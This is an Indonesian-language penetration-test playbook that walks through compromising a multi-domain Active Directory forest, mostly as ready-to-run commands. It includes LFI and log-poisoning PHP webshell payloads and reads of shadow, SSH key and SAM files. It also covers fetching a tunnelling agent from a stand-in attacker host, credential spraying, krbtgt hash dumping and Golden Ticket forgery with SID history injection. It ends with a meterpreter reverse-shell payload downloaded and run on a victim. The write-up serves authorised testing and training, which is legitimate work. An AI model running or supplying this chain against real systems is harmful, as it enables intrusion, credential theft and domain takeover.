# Dokumentasi Lengkap Privilege Escalation dan Pivoting Active Directory

> **Catatan:** Semua IP, domain, kredensial, hash, SID, dan AES key dalam dokumen ini telah disensor/diganti dengan placeholder atau rentang IP dokumentasi (TEST-NET-1/2/3) sesuai RFC 5737. Dokumen ini untuk tujuan edukasi berdasarkan pengalaman pentest internal.

## Executive Summary

Dalam rentang waktu ±6 jam, dilakukan full attack chain pada lingkungan Active Directory multi-domain (parent-child forest), dimulai dari eksploitasi web server (LFI → log poisoning RCE) sebagai initial foothold. Dari sana, ditemukan kredensial internal melalui enumerasi file sensitif, kemudian dilakukan pivoting ke jaringan internal menggunakan Ligolo-ng untuk mencapai segment yang tidak terekspos langsung. Credential spraying di SMB internal membuka akses ke child domain controller, di mana hash krbtgt berhasil di-dump dan dimanfaatkan untuk serangan Golden Ticket dengan SID history injection, sebuah teknik cross-domain trust abuse yang mengeksploitasi kepercayaan antara child dan parent domain untuk mendapatkan hak Domain Admin di parent domain controller tanpa menyentuh kredensial parent domain secara langsung.

## Daftar Isi

1. [Scan Jaringan dan Port](#1-scan-jaringan-dan-port-dengan-nmap)
2. [Mencari Celah di Web](#2-mencari-celah-di-web)
3. [Login ke Web Server via SSH](#3-login-ke-web-server-via-ssh)
4. [Post-Access Enumeration](#4-post-access-enumeration)
5. [Cek Informasi Jaringan](#5-cek-informasi-jaringan)
6. [Mencari File Sensitif](#6-mencari-file-sensitif)
7. [Setup Tunnel dengan Ligolo-ng](#7-setup-tunnel-dengan-ligolo-ng)
8. [Enumerasi Internal Network](#8-enumerasi-internal-network)
9. [Spray SMB Credential & Dump LSA](#9-spray-smb-credential--dump-lsa)
10. [Tambah /etc/hosts](#10-tambah-etchosts)
11. [Dump Hash krbtgt](#11-dump-hash-krbtgt)
12. [Ambil SID Domain](#12-ambil-sid-domain)
13. [Golden Ticket Attack](#13-golden-ticket-attack)
14. [Sinkronisasi Waktu](#14-sinkronisasi-waktu)
15. [Minta Service Ticket dan Dump Admin Hash](#15-minta-service-ticket-dan-dump-admin-hash)
16. [Akses Domain Controller Parent](#16-akses-domain-controller-parent)
17. [Teknik Persisten](#teknik-persisten)
18. [Lateral Movement & Privesc Parent Domain](#lateral-movement-dan-privilege-escalation-parent-domain)

---

## 1. Scan Jaringan dan Port dengan Nmap

```bash
nmap -sV 203.0.113.10
```

Port 80 terbuka, akses web server melalui browser.

## 2. Mencari Celah di Web

### LFI

```bash
# Basic LFI Examples
curl "http://target/index.php?page=../../../../etc/passwd"
curl "http://target/index.php?page=../../../../windows/win.ini"
curl "http://target/index.php?page=../../../../var/log/apache2/access.log"

# Bypass Filters
curl "http://target/index.php?page=..%2f..%2f..%2fetc%2fpasswd"          # URL encoded
curl "http://target/index.php?page=..%252f..%252fetc%252fpasswd"        # Double encoded
curl "http://target/index.php?page=../../../../etc/passwd%00"           # Null byte (old PHP)

# LFI to RCE via Log Poisoning
# Step 1: Inject PHP via User-Agent header (access.log poisoning)
curl -A "<?php system(\$_GET['cmd']); ?>" "http://target/"
# Step 2: Include poisoned log to execute
curl "http://target/index.php?page=../../../../var/log/apache2/access.log&cmd=id"

# Session Hijacking via LFI
curl "http://target/index.php?page=/var/lib/php/sessions/sess_REDACTED"

# File Upload + LFI to RCE
# Upload image with embedded PHP code, then include it
curl "http://target/index.php?page=../../uploads/shell.jpg&cmd=id"

# PHP Wrappers (if allow_url_include=On)
curl "http://target/index.php?page=php://filter/convert.base64-encode/resource=index.php"
curl "http://target/index.php?page=data:text/plain,<?php system(\$_GET['cmd']); ?>&cmd=id"

# Target Files (Linux/Windows)
curl "http://target/index.php?page=/etc/passwd"
curl "http://target/index.php?page=/etc/shadow"
curl "http://target/index.php?page=/etc/hostname"
curl "http://target/index.php?page=/home/user/.ssh/id_rsa"
curl "http://target/index.php?page=C:/Windows/win.ini"
curl "http://target/index.php?page=C:/Windows/System32/config/SAM"
```

### Directory Brute-force

```bash
dirsearch -u http://203.0.113.10 -w /path/to/wordlist/big.txt
feroxbuster -u http://203.0.113.10 -w /path/to/wordlist/medium.txt
gobuster dir -u http://203.0.113.10 -w /path/to/wordlist/big.txt
```

Tujuannya mencari info sensitif seperti credential admin.

## 3. Login ke Web Server via SSH

```bash
ssh <low_priv_user>@203.0.113.10
```

## 4. Post-Access Enumeration

```bash
whoami
hostname
id
sudo -l
sudo id
```

## 5. Cek Informasi Jaringan

```bash
ifconfig
ip a
ip r
route -n
netstat
```

## 6. Mencari File Sensitif

```bash
sudo grep -Rni "<keyword>" / 2>/dev/null
grep -Ril "<keyword>" / 2>/dev/null
find / -type f -iname "<target_filename>" 2>/dev/null
```

Contoh menarik: `places.sqlite` (riwayat browser Firefox)

```bash
cd ~/.mozilla/firefox/<profile-folder>
sqlite3 places.sqlite
.tables
select * from moz_bookmarks;
```

Dari sini ditemukan bookmark berisi kredensial admin panel internal (di-redact).

## 7. Setup Tunnel dengan Ligolo-ng

**Attacker:**

```bash
sudo ip tuntap add user $USER mode tun ligolo
sudo ip link set ligolo up
ligolo-proxy -selfcert
```

**Pivot Machine:**

```bash
wget http://<attacker_ip>:8000/agent
chmod +x agent
./agent -connect <attacker_ip>:11601 -ignore-cert
```

**Attacker:**

```bash
start
listener_add --addr 0.0.0.0:1234 --to 0.0.0.0:4444
sudo ip route add 198.51.100.0/24 dev ligolo
```

## 8. Enumerasi Internal Network

```bash
nmap -sn 198.51.100.0/24
ping 198.51.100.2
cat target.txt
```

```
198.51.100.2
198.51.100.15
198.51.100.30
198.51.100.120
```

## 9. Spray SMB Credential & Dump LSA

```bash
crackmapexec smb target.txt -u <user1> -p '<REDACTED>'
crackmapexec smb 198.51.100.30 -u <user1> -p '<REDACTED>' --lsa
```

Ulangi jika ditemukan credential baru:

```bash
crackmapexec smb target.txt -u <user2> -p '<REDACTED>'
```

## 10. Tambah /etc/hosts

```
198.51.100.2   example.corp dc01.example.corp
198.51.100.120 child.example.corp cdc.child.example.corp
```

## 11. Dump Hash krbtgt

```bash
secretsdump.py -debug enc/<user2>@198.51.100.120 -hashes :<REDACTED_NTLM_HASH> -just-dc-user 'child\krbtgt'
```

Atau:

```bash
secretsdump.py -debug child/<user2>:'<REDACTED>'@cdc.child.example.corp -just-dc-user 'child\krbtgt'
```

## 12. Ambil SID Domain

```bash
lookupsid.py child/<user2>:'<REDACTED>'@child.example.corp
lookupsid.py child/<user2>:'<REDACTED>'@example.corp
```

## 13. Golden Ticket Attack

```bash
impacket-ticketer -aesKey <REDACTED_AES_KEY> \
  -domain child.example.corp \
  -domain-sid <REDACTED_CHILD_SID> \
  -extra-sid <REDACTED_PARENT_SID>-519 Administrator

export KRB5CCNAME=Administrator.ccache
```

## 14. Sinkronisasi Waktu

```bash
sudo apt install ntpsec-ntpdate -y
sudo ntpdig -S 198.51.100.2
```

## 15. Minta Service Ticket dan Dump Admin Hash

```bash
getST.py -spn 'CIFS/dc01.example.corp' -k -no-pass child.example.corp/Administrator
export KRB5CCNAME=Administrator@CIFS_dc01.example.corp@EXAMPLE.CORP.ccache
secretsdump.py -k -no-pass dc01.example.corp -just-dc-user 'example\Administrator'
```

## 16. Akses Domain Controller Parent

```bash
psexec.py child.example.corp/Administrator@dc01.example.corp -k -no-pass -target-ip 198.51.100.2
```

Atau dengan hash:

```bash
psexec.py -debug 'example/Administrator@dc01.example.corp' -hashes <REDACTED_LM>:<REDACTED_NTLM>
```

---

## Teknik Persisten

### Upload Payload

```bash
msfvenom -p windows/x64/meterpreter/reverse_tcp lhost=<attacker_ip> lport=1234 -f exe -o rev.exe
```

### Di Pivot Machine

```bash
ssh <low_priv_user>@203.0.113.10
./agent -connect <attacker_ip>:11601 -ignore-cert
```

### Di Attacker

```bash
ligolo-proxy -selfcert
start
listener_add --addr 0.0.0.0:1234 --to 0.0.0.0:4321
```

### Upload di Victim

```powershell
powershell
Invoke-WebRequest http://<attacker_ip>:123/payloads.exe -OutFile C:\Users\<user>\Downloads\payloads.exe
cd C:\Users\<user>\Downloads
```

### Handler di Kali

```bash
msfconsole
use exploit/multi/handler
set lhost 0.0.0.0
set lport 4321
set payload windows/x64/meterpreter/reverse_tcp
run
```

### Jalankan Payload di Victim

```powershell
.\payloads.exe
```

---

## Lateral Movement dan Privilege Escalation Parent Domain

1. Cek user dengan `creds_all` via meterpreter.
2. Cari DC info:

```powershell
Get-ADDomainController -Server child.example.corp
Get-ADForest
```

3. Dapatkan SID parent/child:

```powershell
Get-DomainSID -Domain child.example.corp
Get-DomainSID -Domain example.corp
```

4. Gunakan ticketer.py:

```bash
impacket-ticketer -aesKey <REDACTED_AES_KEY> -domain child.example.corp -domain-sid <REDACTED_CHILD_SID> -extra-sid <REDACTED_PARENT_SID>-519 Administrator
```

---

## Tools yang Wajib Upload

- `agent` (Ligolo-ng agent)
- `payload.exe`
- `mimikatz.exe`
- `PowerView.ps1`

Import PowerView di PowerShell victim:

```powershell
Import-Module .\PowerView.ps1
```

---

## Ringkasan Teknik

| Fase | Teknik |
|---|---|
| Initial Access | LFI → Log Poisoning RCE |
| Enumeration | Directory brute-force, SQLite history dump |
| Credential Access | Kredensial ditemukan di browser history |
| Pivoting | Ligolo-ng tunneling |
| Lateral Movement | SMB credential spraying (CrackMapExec) |
| Privilege Escalation | krbtgt hash dump → Golden Ticket (child domain) |
| Domain Trust Abuse | SID history injection (child → parent domain) |
| Cross-Domain Access | Kerberos service ticket (getST.py) + secretsdump |
| Persistence | Meterpreter reverse shell via Ligolo pivot |

---

*Disclaimer: Dokumentasi ini dibuat berdasarkan pengalaman pentest pada lingkungan yang memiliki izin resmi. Teknik-teknik ini tidak boleh digunakan pada sistem tanpa izin tertulis dari pemilik sistem.*
